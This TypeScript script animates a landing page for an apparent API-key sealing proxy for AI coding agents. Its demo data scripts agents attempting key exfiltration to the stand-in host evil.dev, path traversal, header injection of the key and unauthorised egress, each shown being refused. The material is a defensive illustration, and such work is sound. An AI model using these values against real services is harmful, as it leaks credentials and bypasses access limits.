import "./landing.css";
import gsap from "gsap";
import { ScrollTrigger } from "gsap/ScrollTrigger";
import Lenis from "lenis";

gsap.registerPlugin(ScrollTrigger);

const reduced = matchMedia("(prefers-reduced-motion: reduce)").matches;
const $ = <T extends Element = HTMLElement>(s: string, r: ParentNode = document) => r.querySelector<T>(s)!;
const $$ = <T extends Element = HTMLElement>(s: string, r: ParentNode = document) => [...r.querySelectorAll<T>(s)];

/* ---------- smooth scroll ---------- */
let lenis: Lenis | null = null;
if (!reduced) {
  lenis = new Lenis({ lerp: 0.1, wheelMultiplier: 1 });
  lenis.on("scroll", ScrollTrigger.update);
  gsap.ticker.add((t) => lenis!.raf(t * 1000));
  gsap.ticker.lagSmoothing(0);
  if (import.meta.env.DEV) (window as unknown as { lenis: Lenis }).lenis = lenis;
}
function scrollToEl(el: Element) {
  if (lenis) lenis.scrollTo(el as HTMLElement, { offset: -80, duration: 1.2 });
  else el.scrollIntoView({ behavior: reduced ? "auto" : "smooth" });
}
for (const a of $$<HTMLAnchorElement>('a[href^="#"]')) {
  a.addEventListener("click", (e) => {
    const t = document.querySelector(a.getAttribute("href")!);
    if (!t) return;
    e.preventDefault();
    scrollToEl(t);
  });
}

/* ---------- pixel wipe between pages ---------- */
const wipe = $(".wipe canvas") as HTMLCanvasElement;
function runWipe(dir: 1 | -1, ms: number): Promise<void> {
  return new Promise((done) => {
    const dpr = Math.min(devicePixelRatio, 2);
    const W = innerWidth, H = innerHeight, size = 56;
    wipe.width = W * dpr; wipe.height = H * dpr;
    const ctx = wipe.getContext("2d")!;
    ctx.scale(dpr, dpr);
    const cols = Math.ceil(W / size), rows = Math.ceil(H / size);
    const cells = Array.from({ length: cols * rows }, (_, i) => ({ x: i % cols, y: Math.floor(i / cols), o: Math.random() * 0.6 + ((i % cols) / cols) * 0.4 }));
    const t0 = performance.now();
    const frame = (now: number) => {
      const p = Math.min(1, (now - t0) / ms);
      ctx.clearRect(0, 0, W, H);
      ctx.fillStyle = "#ff5a1f";
      for (const c of cells) {
        const on = dir === 1 ? c.o < p : c.o >= p;
        if (on) ctx.fillRect(c.x * size, c.y * size, size + 1, size + 1);
      }
      if (p < 1) requestAnimationFrame(frame);
      else done();
    };
    requestAnimationFrame(frame);
  });
}
for (const a of $$<HTMLAnchorElement>("a[data-leave]")) {
  a.addEventListener("click", async (e) => {
    if (e.metaKey || e.ctrlKey || e.shiftKey || e.button !== 0) return;
    e.preventDefault();
    if (reduced) { location.href = a.href; return; }
    await runWipe(1, 380);
    location.href = a.href;
  });
}
addEventListener("pageshow", (e) => {
  if ((e as PageTransitionEvent).persisted) runWipe(-1, 420);
});

/* ---------- copy buttons ---------- */
for (const b of $$<HTMLButtonElement>("[data-copy]")) {
  b.title = "Copy to clipboard";
  b.addEventListener("click", async () => {
    try { await navigator.clipboard.writeText(b.dataset.copy ?? ""); } catch { /* clipboard blocked */ }
    b.classList.add("done");
    setTimeout(() => b.classList.remove("done"), 1400);
  });
}

/* ---------- magnetic buttons ---------- */
if (!reduced && matchMedia("(pointer: fine)").matches) {
  for (const el of $$("[data-magnetic]")) {
    el.addEventListener("pointermove", (e) => {
      const r = el.getBoundingClientRect();
      gsap.to(el, { x: (e.clientX - r.left - r.width / 2) * 0.22, y: (e.clientY - r.top - r.height / 2) * 0.35, duration: 0.4, ease: "power3.out" });
    });
    el.addEventListener("pointerleave", () => gsap.to(el, { x: 0, y: 0, duration: 0.8, ease: "elastic.out(1, 0.4)" }));
  }
}

/* ---------- ticker: loop + live stats ---------- */
const track = $(".tick-track");
track.append(...[...track.children].map((n) => n.cloneNode(true)));
fetch("/api/stats").then((r) => (r.ok ? r.json() : null)).then((s) => {
  if (!s?.vaults) return;
  for (const el of $$("[data-live=vaults]")) el.textContent = `${s.vaults} ${s.vaults === 1 ? "VAULT" : "VAULTS"} · ${s.dids} T3N DIDS LIVE ON TESTNET`;
}).catch(() => {});

/* ---------- split headings ---------- */
for (const h of $$(".split")) {
  const walk = (node: Node) => {
    for (const child of [...node.childNodes]) {
      if (child.nodeType === 3) {
        const frag = document.createDocumentFragment();
        for (const part of (child.textContent ?? "").split(/(\s+)/)) {
          if (!part) continue;
          if (/^\s+$/.test(part)) { frag.append(part); continue; }
          const w = document.createElement("span"); w.className = "sw";
          const i = document.createElement("span"); i.className = "si"; i.textContent = part;
          w.append(i); frag.append(w);
        }
        child.replaceWith(frag);
      } else if (child.nodeType === 1) walk(child);
    }
  };
  walk(h);
}

/* ---------- entrance + scroll reveals ---------- */
if (!reduced) {
  gsap.from(".hero-h .w", { yPercent: 110, duration: 1.1, ease: "expo.out", stagger: 0.12, delay: 0.05 });
  gsap.from(".corner", { scale: 0, transformOrigin: "0 0", duration: 0.6, delay: 0.5, ease: "back.out(3)" });
  for (const h of $$(".split")) {
    gsap.from($$(".si", h), { yPercent: 110, duration: 0.9, ease: "expo.out", stagger: 0.035, scrollTrigger: { trigger: h, start: "top 86%" } });
  }
  ScrollTrigger.batch("[data-reveal]", {
    start: "top 90%",
    onEnter: (els) => gsap.fromTo(els, { y: 26, opacity: 0 }, { y: 0, opacity: 1, duration: 0.9, ease: "expo.out", stagger: 0.08, overwrite: true }),
  });
  gsap.set("[data-reveal]", { opacity: 0 });
  gsap.from(".logos li", { y: 18, opacity: 0, stagger: 0.06, duration: 0.7, ease: "expo.out", scrollTrigger: { trigger: ".logos", start: "top 92%" } });
  gsap.from(".rrow", { x: -20, opacity: 0, stagger: 0.05, duration: 0.7, ease: "expo.out", scrollTrigger: { trigger: ".rtable", start: "top 85%" } });
}

/* ---------- hero scramble ---------- */
const scr = $("[data-scramble]");
const words = scr.dataset.scramble!.split("|");
scr.style.minWidth = `${Math.max(...words.map((w) => w.length))}ch`;
const glyphs = "#%&*+=<>/\\[]{}01";
let wi = 0;
function scramble(to: string) {
  const from = scr.textContent ?? "";
  const len = Math.max(from.length, to.length);
  let f = 0;
  const step = () => {
    f++;
    let out = "";
    for (let i = 0; i < len; i++) {
      const settle = i * 2 + 6;
      out += f >= settle ? (to[i] ?? "") : f > i ? glyphs[(Math.random() * glyphs.length) | 0] : (from[i] ?? "");
    }
    scr.textContent = out;
    if (f < len * 2 + 6) requestAnimationFrame(step);
    else scr.textContent = to;
  };
  requestAnimationFrame(step);
}
if (!reduced) setInterval(() => { if (document.hidden) return; wi = (wi + 1) % words.length; scramble(words[wi]); }, 2600);

/* ---------- nav scroll spy ---------- */
const dot = $(".nav-dot");
const spyLinks = $$<HTMLAnchorElement>("[data-spy]");
function setSpy(id: string | null) {
  let hit: HTMLAnchorElement | undefined;
  for (const a of spyLinks) { const on = a.dataset.spy === id; a.classList.toggle("on", on); if (on) hit = a; }
  if (hit) { dot.style.opacity = "1"; dot.style.transform = `translateX(${hit.offsetLeft + hit.offsetWidth / 2 - 3}px)`; }
  else dot.style.opacity = "0";
}
for (const a of spyLinks) {
  const sec = document.getElementById(a.dataset.spy!);
  if (sec) ScrollTrigger.create({ trigger: sec, start: "top 45%", end: "bottom 45%", onToggle: (st) => st.isActive ? setSpy(a.dataset.spy!) : null });
}
ScrollTrigger.create({ trigger: ".row-hero", start: "top top", end: "bottom 45%", onEnterBack: () => setSpy(null) });

/* ---------- live call demo ---------- */
type Scn = { agent: string; req: string; host: string; read: string; stop: "policy" | "egress" | null; res: string };
const SCN: Record<string, Scn> = {
  ok: { agent: "CLAUDE-CODE", req: "openai · GET /v1/models", host: "API.OPENAI.COM", read: 'glovebox_call { key: "openai", method: "GET", path: "/v1/models" }', stop: null, res: 'HTTP 200 · {"object":"list","data":[…]} · key never entered the context' },
  host: { agent: "CLAUDE-CODE", req: "openai · POST //evil.dev/k", host: "API.OPENAI.COM", read: 'glovebox_call { key: "openai", method: "POST", path: "//evil.dev/k" }', stop: "policy", res: "refused: bad_path · the key is bound to api.openai.com · logged" },
  path: { agent: "CLAUDE-CODE", req: "openai · GET /v1/../admin", host: "API.OPENAI.COM", read: 'glovebox_call { key: "openai", method: "GET", path: "/v1/../admin" }', stop: "policy", res: "refused: bad_path · outside the allowed prefix /v1/ · logged" },
  header: { agent: "CODEX", req: "openai · X-Debug: {{key}}", host: "API.OPENAI.COM", read: 'glovebox_call { key: "openai", path: "/v1/models", headers: { "X-Debug": "{{key}}" } }', stop: "policy", res: "refused: bad_header · the key can't be copied into another header · logged" },
  method: { agent: "CURSOR", req: "openai · DELETE /v1/files", host: "API.OPENAI.COM", read: 'glovebox_call { key: "openai", method: "DELETE", path: "/v1/files" }', stop: "policy", res: "refused: method_not_allowed · this key allows GET and POST · logged" },
  cap: { agent: "CLAUDE-CODE", req: "resend · call 501 of 500", host: "API.RESEND.COM", read: 'glovebox_call { key: "resend", method: "POST", path: "/emails" }', stop: "policy", res: "refused: daily_limit_reached · 500 calls today · resets at 00:00 UTC" },
  egress: { agent: "CURSOR", req: "github · GET /user", host: "API.GITHUB.COM", read: 'glovebox_call { key: "github", method: "GET", path: "/user" }', stop: "egress", res: "egress_denied · cursor was granted api.openai.com only · enforced by T3N" },
  echo: { agent: "CLAUDE-CODE", req: "httpbin · GET /headers", host: "HTTPBIN.ORG", read: 'glovebox_call { key: "httpbin", method: "GET", path: "/headers" }', stop: null, res: 'HTTP 200 · "Authorization": "[sealed by glovebox]" · echo redacted' },
};
const flow = $(".flow");
const packet = $(".packet", flow);
const order = ["agent", "mcp", "policy", "inject", "egress", "host"] as const;
const nodeEl = (n: string) => $(`[data-node="${n}"]`, flow);
const readReq = $("[data-read-req]"), readRes = $("[data-read-res]");
let calls = 0, busy = false, lastUser = 0, packetX = -1;
const center = (el: HTMLElement) => {
  const f = flow.getBoundingClientRect(), r = el.getBoundingClientRect();
  return { x: r.left - f.left + r.width / 2, y: r.top - f.top + r.height / 2 };
};
let trailT = 0;
function trail() {
  const now = performance.now();
  packetX = gsap.getProperty(packet, "x") as number;
  if (now - trailT < 28) return;
  trailT = now;
  const t = document.createElement("span");
  t.className = "trail";
  t.style.left = `${packetX}px`; t.style.top = `${gsap.getProperty(packet, "y")}px`;
  flow.append(t);
  setTimeout(() => t.remove(), 700);
}
function play(key: string, byUser = false) {
  const s = SCN[key];
  if (!s) return;
  if (byUser) lastUser = performance.now();
  for (const b of $$<HTMLButtonElement>(".flow-tabs button")) b.setAttribute("aria-selected", String(b.dataset.scn === key));
  gsap.killTweensOf(packet);
  busy = true;
  calls++;
  $("[data-count]").textContent = `#${calls}`;
  $("[data-agent-name]", flow).textContent = s.agent;
  $("[data-req]", flow).textContent = s.req;
  $("[data-host]", flow).textContent = s.host;
  readReq.textContent = s.read;
  readRes.className = "pending"; readRes.textContent = "in the enclave…";
  for (const n of order) nodeEl(n).classList.remove("pass", "block");
  packet.classList.remove("burst");
  const stopAt = s.stop ? order.indexOf(s.stop) : order.length - 1;
  const start = center(nodeEl("agent"));
  gsap.set(packet, { x: start.x, y: start.y, opacity: 1, scale: 1 });
  const tl = gsap.timeline({ onComplete: () => { busy = false; } });
  nodeEl("agent").classList.add("pass");
  for (let i = 1; i <= stopAt; i++) {
    const n = order[i];
    tl.to(packet, { ...center(nodeEl(n)), duration: reduced ? 0.01 : 0.42, ease: "power2.inOut", onUpdate: trail, onComplete: () => nodeEl(n).classList.add(s.stop === n ? "block" : "pass") });
    if (s.stop === n) {
      tl.add(() => { packet.classList.add("burst"); readRes.className = "no"; readRes.textContent = s.res; });
      return;
    }
    tl.to({}, { duration: 0.08 });
  }
  // response travels back to the agent
  tl.to(packet, { ...center(nodeEl("agent")), duration: reduced ? 0.01 : 0.7, ease: "power3.inOut", onUpdate: trail });
  tl.add(() => { readRes.className = "ok"; readRes.textContent = s.res; gsap.to(packet, { opacity: 0, duration: 0.3 }); });
}
for (const b of $$<HTMLButtonElement>(".flow-tabs button")) b.addEventListener("click", () => play(b.dataset.scn!, true));
for (const r of $$<HTMLButtonElement>(".rrow")) {
  r.title = "Replay this in the demo above";
  r.addEventListener("click", () => { scrollToEl(flow.closest(".row")!); setTimeout(() => play(r.dataset.play!, true), lenis ? 900 : 300); });
}
const auto = ["ok", "host", "path", "header", "egress", "echo"];
let ai = 0, flowVisible = false;
new IntersectionObserver(([e]) => { flowVisible = e.isIntersecting; }, { threshold: 0.35 }).observe(flow);
setTimeout(() => play("ok"), 900);
setInterval(() => {
  if (!flowVisible || busy || document.hidden || performance.now() - lastUser < 9000) return;
  ai = (ai + 1) % auto.length;
  play(auto[ai]);
}, 3400);
addEventListener("resize", () => { if (!busy) gsap.set(packet, { opacity: 0 }); });

/* ---------- dither pixel field ---------- */
const cv = $(".pixels", flow) as HTMLCanvasElement;
const cx = cv.getContext("2d")!;
const BAYER = [0, 8, 2, 10, 12, 4, 14, 6, 3, 11, 1, 9, 15, 7, 13, 5].map((v) => (v + 0.5) / 16);
let mouseX = -1, pv = false, seeds: Float32Array = new Float32Array(0), cols = 0, rows = 0;
const CELL = 11;
function sizePixels() {
  const dpr = Math.min(devicePixelRatio, 2);
  const w = cv.clientWidth, h = cv.clientHeight;
  cv.width = w * dpr; cv.height = h * dpr;
  cx.setTransform(dpr, 0, 0, dpr, 0, 0);
  cols = Math.ceil(w / CELL); rows = Math.ceil(h / CELL);
  seeds = new Float32Array(cols * rows).map(() => Math.random() * 6.28);
}
sizePixels();
addEventListener("resize", sizePixels);
flow.addEventListener("pointermove", (e) => { mouseX = e.clientX - flow.getBoundingClientRect().left; });
flow.addEventListener("pointerleave", () => { mouseX = -1; });
new IntersectionObserver(([e]) => { pv = e.isIntersecting; }, { rootMargin: "100px" }).observe(cv);
function drawPixels(t: number) {
  requestAnimationFrame(drawPixels);
  if (!pv) return;
  const w = cv.clientWidth, h = cv.clientHeight;
  cx.clearRect(0, 0, w, h);
  cx.fillStyle = "#ff5a1f";
  const ts = t / 1000;
  const px = busy && (gsap.getProperty(packet, "opacity") as number) > 0 ? packetX : -1;
  for (let y = 0; y < rows; y++) {
    const yb = (rows - 1 - y) / rows; // 0 at bottom
    for (let x = 0; x < cols; x++) {
      const xn = (x + 0.5) / cols;
      const mx = x * CELL;
      let d = Math.exp(-(((xn - 0.5) / 0.32) ** 2)) * 1.08 - yb * 1.05;
      if (mouseX >= 0) d += Math.exp(-(((mx - mouseX) / 90) ** 2)) * 0.55 * (1 - yb * 0.4);
      if (px >= 0) d += Math.exp(-(((mx - px) / 60) ** 2)) * 0.35;
      if (!reduced) d += Math.sin(ts * 1.4 + seeds[y * cols + x]) * 0.07;
      if (d > BAYER[(y % 4) * 4 + (x % 4)]) {
        const s = d > 0.95 ? CELL : CELL - 3;
        cx.fillRect(x * CELL + (CELL - s) / 2, y * CELL + (CELL - s) / 2, s, s);
      }
    }
  }
}
requestAnimationFrame(drawPixels);

/* ---------- isometric agents ---------- */
const iso = $(".iso");
const revoked = new Set<number>([3]);
const paintIso = (hover: number | null) => {
  for (const g of $$(`.link`, iso)) { const i = Number((g as HTMLElement).dataset.agent); g.classList.toggle("on", hover === i && !revoked.has(i)); g.classList.toggle("revoked", revoked.has(i)); }
  for (const g of $$(`.agent`, iso)) { const i = Number((g as HTMLElement).dataset.agent); g.classList.toggle("on", hover === i); g.classList.toggle("revoked", revoked.has(i)); }
  for (const l of $$(`.iso-label[data-agent]`, iso)) {
    const i = Number((l as HTMLElement).dataset.agent);
    l.classList.toggle("on", hover === i);
    const base = l.textContent!.replace(/ · .*/, "");
    l.textContent = revoked.has(i) ? `${base} · REVOKED` : hover === i ? `${base} · CLICK TO REVOKE` : base;
  }
};
for (const g of $$(".agent", iso)) {
  const i = Number((g as HTMLElement).dataset.agent);
  g.addEventListener("pointerenter", () => paintIso(i));
  g.addEventListener("pointerleave", () => paintIso(null));
  const toggle = () => { revoked.has(i) ? revoked.delete(i) : revoked.add(i); paintIso(i); };
  g.addEventListener("click", toggle);
  g.addEventListener("keydown", (e) => { if ((e as KeyboardEvent).key === "Enter" || (e as KeyboardEvent).key === " ") { e.preventDefault(); toggle(); } });
}
paintIso(null);
let li = 0;
if (!reduced) setInterval(() => {
  const links = $$(".link", iso);
  links.forEach((l) => l.classList.remove("flow"));
  for (let k = 0; k < links.length; k++) { li = (li + 1) % links.length; if (!revoked.has(li)) break; }
  if (!revoked.has(li)) links[li].classList.add("flow");
}, 1500);

/* ---------- how it works: typed terminal ---------- */
const TERM: { title: string; lines: string }[] = [
  { title: "terminal · seal", lines: `<span class="c">$</span> npx glovebox-mcp add openai --preset openai\n<span class="c">? Key value:</span> ••••••••••••••••••••\n<span class="g">✓</span> enclave attestation checked (Intel TDX)\n<span class="g">✓</span> sealed <span class="h">openai</span> → api.openai.com\n  methods GET POST · paths /v1/ · 500/day\n  fingerprint 9c2e1a07` },
  { title: "terminal · grant", lines: `<span class="c">$</span> npx glovebox-mcp setup --name cursor\n<span class="g">✓</span> agent <span class="h">cursor</span>  did:t3n:3d7e91…6a47\n<span class="g">✓</span> 2,000 credits moved (about 13 calls)\n<span class="g">✓</span> grant: call + list · api.openai.com · 30 days\n  agent key saved to ~/.glovebox/agent.json (600)` },
  { title: "claude code · call", lines: `<span class="c">&gt;</span> list my OpenAI models\n<span class="h">⏺ glovebox_call</span> {"key":"openai","path":"/v1/models"}\n  <span class="g">HTTP 200</span>\n  {"object":"list","data":[{"id":"gpt-…"}, …]}\n  key in context: <span class="h">none</span>` },
];
const termEl = $("[data-term]"), termTitle = $("[data-term-title]");
let typing = 0, curStep = -1;
function showStep(i: number) {
  if (i === curStep) return;
  curStep = i;
  for (const li of $$(".how-steps li")) li.classList.toggle("on", Number(li.dataset.step) === i);
  termTitle.textContent = TERM[i].title;
  const html = TERM[i].lines;
  const id = ++typing;
  if (reduced) { termEl.innerHTML = html; return; }
  // type the visible text while keeping the colour spans: reveal by character count
  const tmp = document.createElement("div"); tmp.innerHTML = html;
  const total = tmp.textContent!.length;
  let n = 0;
  const tick = () => {
    if (id !== typing) return;
    n = Math.min(total, n + 3);
    termEl.innerHTML = cut(html, n) + (n < total ? '<span class="caret"></span>' : '\n<span class="caret"></span>');
    if (n < total) requestAnimationFrame(tick);
  };
  tick();
}
function cut(html: string, n: number): string {
  let out = "", count = 0, i = 0;
  while (i < html.length && count < n) {
    if (html[i] === "<") { const j = html.indexOf(">", i); out += html.slice(i, j + 1); i = j + 1; continue; }
    if (html[i] === "&") { const j = html.indexOf(";", i); out += html.slice(i, j + 1); i = j + 1; count++; continue; }
    out += html[i++]; count++;
  }
  // close any open spans
  const open = (out.match(/<span/g) ?? []).length - (out.match(/<\/span>/g) ?? []).length;
  return out + "</span>".repeat(Math.max(0, open));
}
for (const li of $$(".how-steps li")) {
  const i = Number(li.dataset.step);
  li.addEventListener("click", () => showStep(i));
  ScrollTrigger.create({ trigger: li, start: "top 62%", end: "bottom 62%", onToggle: (st) => st.isActive && showStep(i) });
}
ScrollTrigger.create({ trigger: ".how", start: "top 75%", once: true, onEnter: () => { if (curStep < 0) showStep(0); } });

/* ---------- footer landscape: road, van, parallax ---------- */
const svg = $(".land-svg") as unknown as SVGSVGElement;
const NS = "http://www.w3.org/2000/svg";
const center_ = document.createElementNS(NS, "path");
center_.setAttribute("d", "M738 316C712 326 700 338 716 352C744 376 806 392 770 420C720 458 612 470 594 512C586 532 596 550 606 580");
const L = center_.getTotalLength();
const widthAt = (t: number) => 2 + 128 * Math.pow(t, 1.9);
const left: string[] = [], right: string[] = [], edgeL: string[] = [], edgeR: string[] = [];
const N = 90;
for (let k = 0; k <= N; k++) {
  const t = k / N;
  const p = center_.getPointAtLength(t * L), q = center_.getPointAtLength(Math.min(L, t * L + 1));
  let nx = -(q.y - p.y), ny = q.x - p.x; const m = Math.hypot(nx, ny) || 1; nx /= m; ny /= m;
  const w = widthAt(t) / 2;
  left.push(`${(p.x + nx * w).toFixed(1)},${(p.y + ny * w).toFixed(1)}`);
  right.unshift(`${(p.x - nx * w).toFixed(1)},${(p.y - ny * w).toFixed(1)}`);
  edgeL.push(`${(p.x + nx * w * 0.86).toFixed(1)},${(p.y + ny * w * 0.86).toFixed(1)}`);
  edgeR.push(`${(p.x - nx * w * 0.86).toFixed(1)},${(p.y - ny * w * 0.86).toFixed(1)}`);
}
$(".road", svg).setAttribute("d", `M${left.join("L")}L${right.join("L")}Z`);
$(".road-edge", svg).setAttribute("d", `M${edgeL.join("L")}M${edgeR.join("L")}`);
$(".road-dash", svg).setAttribute("d", center_.getAttribute("d")!);
const van = $(".van", svg);
let landVisible = false;
new IntersectionObserver(([e]) => { landVisible = e.isIntersecting; }, { rootMargin: "80px" }).observe(svg);
const drive = (t: number) => {
  requestAnimationFrame(drive);
  if (!landVisible) return;
  const u = 1 - ((t / 16000) % 1); // drives away from the viewer
  const p = center_.getPointAtLength(u * L), q = center_.getPointAtLength(Math.max(0, u * L - 2));
  const s = 0.25 + 1.5 * Math.pow(u, 1.6);
  const flip = q.x - p.x < 0 ? -1 : 1;
  const ang = Math.max(-18, Math.min(18, (Math.atan2(q.y - p.y, Math.abs(q.x - p.x)) * 180) / Math.PI * 0.5));
  van.setAttribute("transform", `translate(${p.x.toFixed(1)} ${(p.y - 1).toFixed(1)}) rotate(${(ang * flip).toFixed(1)}) scale(${(s * flip).toFixed(3)} ${s.toFixed(3)})`);
};
if (!reduced) requestAnimationFrame(drive);
else van.setAttribute("transform", "translate(700 430) scale(1)");
if (!reduced) {
  for (const g of $$(".lyr", svg)) {
    const d = Number((g as HTMLElement).dataset.depth);
    gsap.fromTo(g, { y: 140 * d }, { y: 0, ease: "none", scrollTrigger: { trigger: ".land", start: "top bottom", end: "bottom bottom", scrub: true } });
  }
}
